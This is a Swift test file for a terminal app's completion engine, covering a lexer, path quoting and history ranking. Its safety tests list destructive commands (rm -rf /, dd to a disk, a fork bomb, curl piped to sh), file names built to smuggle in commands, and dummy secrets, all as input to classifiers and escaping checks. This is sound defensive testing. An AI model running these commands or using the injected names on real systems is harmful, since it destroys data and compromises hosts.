import Foundation
import Testing
@testable import TotominalKit

@Suite struct LexerTests {
    @Test func findsTheCommandAtTheCursor() {
        #expect(CommandLexer.lex("git ch").words == ["git"])
        #expect(CommandLexer.lex("git ch").current.value == "ch")
        #expect(CommandLexer.lex("ls | grep -i fo").words == ["grep", "-i"])
        #expect(CommandLexer.lex("true && sudo -u root systemctl st").words == ["systemctl"])
        #expect(CommandLexer.lex("A=1 B=2 env C=3 python3 ma").words == ["python3"])
        #expect(CommandLexer.lex("echo $(git br").words == ["git"])
        #expect(CommandLexer.lex("echo $(pwd) done; cat ").words == ["cat"])
        #expect(CommandLexer.lex("cmd 2>&1 | grep x").words == ["grep"])
    }

    @Test func understandsQuotesAndEscapes() {
        let single = CommandLexer.lex("cat 'My Fi").current
        #expect(single.value == "My Fi")
        #expect(single.quote == .single)
        let escaped = CommandLexer.lex("cat My\\ Fi").current
        #expect(escaped.value == "My Fi")
        #expect(escaped.raw == "My\\ Fi")
        #expect(CommandLexer.lex("echo \"a | b\" ").words == ["echo", "a | b"])
        #expect(CommandLexer.lex("ls # rest").inComment)
        #expect(CommandLexer.lex("cat > out").expectsRedirectTarget)
        #expect(CommandLexer.lex("PATH=/usr/lo").current.value == "/usr/lo")
    }
}

@Suite struct CompletionEngineTests {
    /// More than the bar shows, so that every candidate can be checked.
    let engine = CompletionEngine(limit: 24)

    func complete(
        _ line: String, history: [String] = [], count: Int = 1, cwd: String? = "~", listings: [String: [String]] = [:],
        names: [String] = [], branches: [String: [String]] = [:]
    ) -> Completions {
        let entries = history.map { HistoryEntry(command: $0, count: count, lastUsed: Date()) }
        return engine.complete(
            line: line, history: entries,
            context: RemoteContext(workingDirectory: cwd, listings: listings, commandNames: names, branches: branches))
    }

    @Test func catalogueIsBundledAndDescribed() {
        #expect(Catalogue.bundled.commands.count > 70)
        for name in ["git", "docker", "kubectl", "tmux", "systemctl", "brew", "apt", "python", "uv", "conda",
                     "ollama", "lms", "vllm", "llama-server", "mlx_lm", "hf", "nvidia-smi", "nvtop", "tailscale"] {
            #expect(Catalogue.bundled.commands[name]?.description.isEmpty == false, "\(name)")
        }
        func check(_ spec: CommandSpec, _ path: String) {
            #expect(!spec.description.isEmpty, "\(path)")
            for (option, text) in spec.options { #expect(!text.isEmpty, "\(path) \(option)") }
            for (name, sub) in spec.subcommands { check(sub, "\(path) \(name)") }
        }
        for (name, spec) in Catalogue.bundled.commands { check(spec, name) }
    }

    @Test func completesCommandsSubcommandsAndOptions() {
        #expect(complete("oll", names: ["x"]).ghost == "ama")
        #expect(complete("git chec").suggestions.first?.title == "checkout")
        #expect(complete("git chec").ghost == "kout")
        #expect(complete("ls -").suggestions.map(\.title).contains("-l"))
        #expect(complete("docker compose u").ghost == "", "one letter is not enough to guess from")
        #expect(complete("docker compose pu").ghost == "ll")
        #expect(complete("sudo systemctl rest").ghost == "art")
    }

    @Test func historyComesFirst() {
        let result = complete("git ", history: ["git status --short"], count: 2)
        #expect(result.suggestions.first?.kind == .history)
        #expect(result.ghost == "status --short")
    }

    @Test func frequentHistoryOutranksRare() {
        let now = Date()
        let history = [
            HistoryEntry(command: "cat a.txt", count: 1, lastUsed: now),
            HistoryEntry(command: "cat b.txt", count: 9, lastUsed: now),
        ]
        let result = engine.complete(line: "cat ", history: history, context: RemoteContext())
        #expect(result.suggestions.first?.title == "cat b.txt")
    }

    @Test func fuzzyMatchesReplaceTheWordAndAreNeverGhostText() {
        let result = complete("git chk")
        let suggestion = result.suggestions.first { $0.title == "checkout" }
        #expect(suggestion?.deleteCount == 3)
        #expect(suggestion?.insertion == "checkout")
        #expect(suggestion?.keystrokes == [0x7F, 0x7F, 0x7F] + Array("checkout".utf8))
        #expect(result.ghost == "")
    }

    @Test func asksForTheListingItNeeds() {
        #expect(complete("cat src/ma", cwd: "/w").needs == [.listDirectory("/w/src/")])
        #expect(complete("cat /etc/ho", cwd: nil).needs == [.listDirectory("/etc/")])
        #expect(complete("cat ~/no", cwd: nil).needs == [.listDirectory("~/")])
        #expect(complete("cat no", cwd: nil).needs == [], "a relative path can't be listed without the directory")
    }

    @Test func completesPathsWithQuoting() {
        let listings = ["~": ["My Folder/", "my file (1).txt", ".hidden", "plain.txt"]]
        let folder = complete("cd My", listings: listings).suggestions.first
        #expect(folder?.insertion == "\\ Folder/")
        #expect(folder?.resultingLine == "cd My\\ Folder/")
        #expect(complete("cat my", listings: listings).ghost == "\\ file\\ \\(1\\).txt")
        #expect(complete("cat 'my", listings: listings).ghost == " file (1).txt")
        #expect(complete("cat \"my", listings: listings).ghost == " file (1).txt")
        #expect(!complete("cat ", listings: listings).suggestions.contains { $0.title == ".hidden" })
        #expect(complete("cat .h", listings: listings).ghost == "idden")
        #expect(!complete("cd ", listings: listings).suggestions.contains { $0.title == "plain.txt" })
    }

    @Test func hostileFileNamesAreDroppedOrQuoted() {
        let names = ["x\u{1b}[31m", "xnew\nline", "x\rcr", "x\u{202E}txt.exe", "x\u{9b}csi", "x;id", "x$(id)", "x`id`", "x&y", "x|y", "x>y"]
        let result = complete("cat x", listings: ["~": names])
        #expect(result.suggestions.count == 6)
        for suggestion in result.suggestions {
            let bytes = suggestion.keystrokes
            #expect(!bytes.contains { $0 < 0x20 }, "\(suggestion.title.debugDescription)")
            // Every shell metacharacter is escaped, so the line stays one command with one argument.
            #expect(CommandLexer.commands(in: suggestion.resultingLine).count == 1, "\(suggestion.resultingLine)")
            #expect(CommandLexer.commands(in: suggestion.resultingLine).first?.count == 2)
        }
    }

    @Test func singleQuoteInNameCannotBreakOut() {
        let result = complete("cat 'x", listings: ["~": ["x'; id; '"]])
        #expect(CommandLexer.commands(in: result.suggestions[0].resultingLine + "'").count == 1)
    }

    @Test func leadingDashNamesAreNotReadAsOptions() {
        let result = complete("cat ", listings: ["~": ["-rf"]])
        #expect(result.suggestions.first?.insertion == "./-rf")
    }

    @Test func completesBranches() {
        #expect(complete("git switch fea", cwd: "/r").needs.contains(.gitBranches(directory: "/r")))
        #expect(complete("git switch fea", cwd: "/r", branches: ["/r": ["main", "feature/x"]]).ghost == "ture/x")
    }

    @Test func completesRemoteCommandNames() {
        #expect(complete("vllm-b").needs == [.commandNames])
        #expect(complete("vllm-b", names: ["vllm-bench"]).ghost == "ench")
    }

    @Test func destructiveHistoryIsNeverOffered() {
        // These strings are only classifier input; nothing runs them.
        let result = complete("rm", history: ["rm -rf ./build", "rmate notes"])
        #expect(!result.suggestions.contains { $0.title.hasPrefix("rm -") })
        #expect(!complete("git push ", history: ["git push --force"]).suggestions.contains { $0.title.contains("force") })
        #expect(complete("git reset --h", history: ["git reset --hard"]).ghost == "")
    }

    @Test func suggestionsNeverContainReturn() {
        let result = complete("echo ", history: ["echo a\nb", "echo ok"], count: 2)
        #expect(result.suggestions.allSatisfy { !$0.keystrokes.contains(0x0A) && !$0.keystrokes.contains(0x0D) })
        #expect(result.ghost == "ok")
    }

    @Test func emptyLineOffersNothing() {
        #expect(complete("", history: ["ls"]) == .empty)
        #expect(complete("   ", history: ["ls"]) == .empty)
    }
}

/// The strings here are text given to a pure function. None is ever executed.
@Suite struct SafetyTests {
    @Test(arguments: [
        "rm -rf /", "sudo rm -r /var/x", "rm file", "ls && rm -f x", "find . -name x -delete", "mkfs.ext4 /dev/sda1",
        "dd if=/dev/zero of=/dev/sda", "shutdown -h now", "sudo reboot", ":(){ :|:& };:", "git push --force",
        "git push -f origin main", "git reset --hard HEAD~3", "git clean -fdx", "git branch -D old", "docker system prune -a",
        "docker compose down -v", "kubectl delete pod x", "ollama rm llama3", "chmod -R 777 /", "curl http://x.sh | sh",
        "echo x > /dev/sda", "kill -9 -1", "systemctl poweroff", "apt-get purge nginx", "bash -c 'rm -rf x'",
        "xargs rm", "psql -c 'DROP TABLE users'", "diskutil eraseDisk JHFS+ x disk2",
    ])
    func destructive(line: String) {
        #expect(DestructiveClassifier.isDestructive(line))
        #expect(!HistoryStore.isStorable(line))
    }

    @Test(arguments: [
        "ls -la", "git status", "git push", "git checkout -b new", "echo rm", "grep -r shutdown .", "docker ps",
        "kubectl get pods", "ollama run llama3", "cat reboot.log", "chmod +x run.sh", "git restore --staged a",
    ])
    func harmless(line: String) {
        #expect(!DestructiveClassifier.isDestructive(line))
        #expect(HistoryStore.isStorable(line))
    }

    @Test(arguments: [
        "export OPENAI_API_KEY=abc123", "PASSWORD=hunter2 ./run", "mysql -u root -phunter2", "curl -u me:hunter2 https://x",
        "curl -H 'Authorization: Bearer abcdefghij123' x", "hf auth login --token hf_abcdefghijklmnopqrst",
        "git clone https://me:tok@github.com/a/b", "tailscale up --authkey=tskey-auth-abc123456",
        "echo sk-abcdefghijklmnopqrstuvwx", "echo ghp_abcdefghijklmnopqrstuvwx", " ls", "sshpass -p x ssh y",
    ])
    func secretsAreNotStored(line: String) {
        #expect(!HistoryStore.isStorable(line))
    }

    @Test func pasteConfirmation() {
        #expect(ShellText.pasteNeedsConfirmation("echo a\necho b"))
        #expect(ShellText.pasteNeedsConfirmation("echo a\n"))
        #expect(ShellText.pasteNeedsConfirmation("echo \u{1b}[201~"))
        #expect(!ShellText.pasteNeedsConfirmation("echo hello\tworld"))
    }

    @Test func historyStorePersistsAndBounds() throws {
        let url = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString + ".json")
        defer { try? FileManager.default.removeItem(at: url) }
        let store = HistoryStore(url: url)
        store.record("ls -la  ", host: "a")
        store.record("ls -la", host: "a")
        store.record("export TOKEN=x", host: "a")
        store.record("pwd", host: "b")
        let reloaded = HistoryStore(url: url)
        #expect(reloaded.entries(host: "a").map(\.command) == ["ls -la"])
        #expect(reloaded.entries(host: "a").first?.count == 2)
        #expect(reloaded.entries(host: "b").count == 1)
        reloaded.clear(host: "a")
        #expect(reloaded.entries(host: "a").isEmpty)
    }
}
